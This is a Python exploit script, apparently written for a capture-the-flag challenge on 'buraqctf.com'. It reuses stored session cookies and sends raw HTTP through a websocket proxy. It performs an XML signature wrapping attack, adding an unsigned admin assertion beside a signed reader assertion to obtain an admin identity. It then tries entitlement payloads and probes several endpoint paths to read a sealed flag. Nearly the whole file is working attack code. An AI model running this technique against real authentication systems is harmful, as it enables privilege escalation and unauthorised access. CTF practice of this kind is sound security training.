import asyncio, http.cookiejar, json, os, sys, xml.etree.ElementTree as ET
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def do_req(method, path, body=None):
    for attempt in range(5):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                if body is not None:
                    data = json.dumps(body)
                    raw = (f'{method} {path} HTTP/1.1\r\nHost: l\r\n'
                           f'Content-Type: application/json\r\n'
                           f'Content-Length: {len(data.encode("utf-8"))}\r\n'
                           f'Connection: close\r\n\r\n{data}')
                else:
                    raw = f'{method} {path} HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n'
                await ws.send(raw.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    h, b = s.split('\r\n\r\n', 1)
                    return int(h.split(' ', 2)[1]), b
                if s:
                    return 0, s
                raise Exception("empty")
        except Exception as e:
            if attempt < 4:
                await asyncio.sleep(2)
            else:
                return -1, str(e)

async def main():
    # Get assertion
    s, b = await do_req('POST', '/assertion', {})
    xml = json.loads(b)['xml']
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    # Get admin identity
    wrapped = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
               f'<Signature Reference="#{aid}">{sig}</Signature>'
               f'<Assertion><Role>admin</Role></Assertion></Envelope>')
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/verify', {'xml': wrapped})
    admin_id = json.loads(b)['identity']
    print(f'Admin ID: {admin_id}')
    
    ns = 'urn:archive:entitlements'
    
    # Try with XML declaration (Python ET UTF-8 produces this)
    ET.register_namespace('', ns)
    rights = ET.Element(f'{{{ns}}}Rights')
    right = ET.SubElement(rights, f'{{{ns}}}Right')
    right.text = 'sealed-read'
    
    # This is what Python ET produces with encoding="utf-8":
    xml_bytes = ET.tostring(rights, encoding='utf-8')
    xml_decl = xml_bytes.decode('utf-8')  # includes <?xml version='1.0' encoding='utf-8'?>
    print(f'ET utf-8 output: {xml_decl}')
    
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/entitle', {'identity': admin_id, 'xml': xml_decl})
    print(f'With XML decl: [{s}] {b}')
    
    # Try with the byte prefix
    xml_no_decl = ET.tostring(rights, encoding='unicode')
    print(f'ET unicode output: {xml_no_decl}')
    
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/entitle', {'identity': admin_id, 'xml': xml_no_decl})
    print(f'No XML decl: [{s}] {b}')
    
    # Maybe the problem is that the HMAC on the identity token is wrong?
    # Let me try using the reader identity first
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/verify', {'xml': xml})
    reader_id = json.loads(b)['identity']
    
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/entitle', {'identity': reader_id, 'xml': xml_decl})
    print(f'Reader + xml_decl: [{s}] {b}')
    
    # Maybe the endpoint requires a different HTTP method?
    await asyncio.sleep(0.5)
    s, b = await do_req('PUT', '/entitle', {'identity': admin_id, 'xml': xml_decl})
    print(f'PUT /entitle: [{s}] {b}')
    
    # Maybe the endpoint URL is different?
    for path in ['/entitle/', '/entitlements', '/entitlement', '/grant', '/rights']:
        await asyncio.sleep(0.5)
        s, b = await do_req('POST', path, {'identity': admin_id, 'xml': xml_decl})
        print(f'POST {path}: [{s}] {b}')
    
    # Let me also try the recover variations
    for path in ['/recover', '/recover/', '/flag', '/read', '/sealed-read']:
        await asyncio.sleep(0.5)
        s, b = await do_req('POST', path, {'entitlement': admin_id})
        print(f'POST {path}: [{s}] {b}')

asyncio.run(main())
